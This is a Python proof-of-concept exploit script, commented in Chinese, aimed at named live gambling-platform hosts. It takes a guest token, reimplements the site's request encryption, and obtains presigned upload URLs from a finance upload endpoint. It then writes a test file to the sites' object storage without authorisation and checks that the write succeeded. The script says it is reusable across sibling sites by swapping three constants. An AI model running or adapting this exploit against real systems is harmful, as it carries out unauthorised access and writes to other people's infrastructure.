#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
WG-lobby 系（新葡京/博彩白标，/hall/api）游客 token -> OSS 预签名 PUT 凭证 -> 真实写入
用法: python3 wg_lobby_presigned_oss_write.py
仅替换 TARGET / SITE / OSS_HOST 三处即可复用；同族站点 siteCode 不同。
"""
import base64, hashlib, json, os, sys
import requests

TARGET   = "https://www.qitian.me"      # 业务后端（前端 api_domain）
SITE     = "1169"                        # siteCode
FRONT    = "qtyl001.com"                 # 前端域名，作为 domain 头
OSS_HOST = "https://7t333.cc"            # 静态 OSS 自定义域（从 presigned 的 path 对应域取）
UA       = os.environ.get("ARTEX_UA", "Mozilla/5.0")

IV = b"5421698523412578"

def md5hex(b: bytes) -> str:
    return hashlib.md5(b).hexdigest()

def aes_key(token: str) -> bytes:
    # k1 分支: gk = md5(token + md5hex(token)).slice(2,18)   —— 注意是 hex 串切片，不是原始 16 字节
    return md5hex((token + md5hex(token.encode())).encode())[2:18].encode()

def enc(token: str, obj) -> str:
    from Crypto.Cipher import AES
    from Crypto.Util.Padding import pad
    data = json.dumps(obj, separators=(",", ":")).encode()
    c = AES.new(aes_key(token), AES.MODE_CBC, IV)
    return base64.b64encode(c.encrypt(pad(data, 16))).decode()

def dec(token: str, b64: str):
    from Crypto.Cipher import AES
    from Crypto.Util.Padding import unpad
    c = AES.new(aes_key(token), AES.MODE_CBC, IV)
    return json.loads(unpad(c.decrypt(base64.b64decode(b64)), 16))

def main():
    s = requests.Session()
    s.trust_env = False   # 关键：不要走本机代理，否则可能拿到代理页造成假阴性
    s.headers.update({"user-agent": UA})

    # 0) 游客 token（前端自动下发，无需登录）
    r = s.get(f"{TARGET}/hall/api/gohal/getSysInfo?siteCode={SITE}",
              headers={"sitecode": SITE, "domain": FRONT}, timeout=20)
    print("[0] getSysInfo", r.status_code, r.text[:200])
    token = r.json()["data"]["token"]

    # 1) 构造待写对象：1x1 PNG（70B）
    png = bytes.fromhex(
        "89504e470d0a1a0a0000000d49484452000000010000000108060000001f15c4"
        "890000000a49444154789c6360000002000154a24f5f0000000049454e44ae426082")
    file_md5_b64 = base64.b64encode(hashlib.md5(png).digest()).decode()

    # 2) 换预签名
    body = {"deviceFingerprint": "",
            "fileInfos": [{"fileSize": len(png), "fileMd5": file_md5_b64, "fileType": "image/png"}]}
    r = s.post(f"{TARGET}/hall/api/finance/upload/presigned/urls",
               headers={"token": token, "sitecode": SITE,
                        "x-data-mode": "chipher", "content-type": "text/plain"},
               data=enc(token, body), timeout=20)
    print("[2] presigned", r.status_code, r.text[:300])
    if r.text.strip().startswith("{"):
        j = r.json()                      # 未加密直出
    else:
        j = dec(token, r.text)            # 加密信封
    if j.get("code") != 1:
        sys.exit(f"签发失败: {j}")
    item = j["data"][0]
    key, path, hdrs = item["objectKey"], item["path"], item["headers"]
    print("[2] objectKey =", key, " expireAt =", item.get("expireAt"))

    # 3) PUT 到 OSS 自定义域（headers 逐字回填）
    url = OSS_HOST + path
    h = {k: str(v) for k, v in hdrs.items()}
    r = s.put(url, data=png, headers=h, timeout=20)
    etag = (r.headers.get("ETag") or "").strip('"').lower()
    print("[3] PUT", r.status_code, "ETag =", etag, "expect =", md5hex(png))
    assert r.status_code == 200 and etag == md5hex(png), "写入未成立"

    # 4) 阴性对照：ACL private => 匿名 GET 必须 403
    r = s.get(OSS_HOST + "/" + key, timeout=20)
    print("[4] anon GET", r.status_code, r.text[:120])
    print("CONCLUSION: write-only surface (unexpected storage write), no read-back / no path control")

if __name__ == "__main__":
    main()
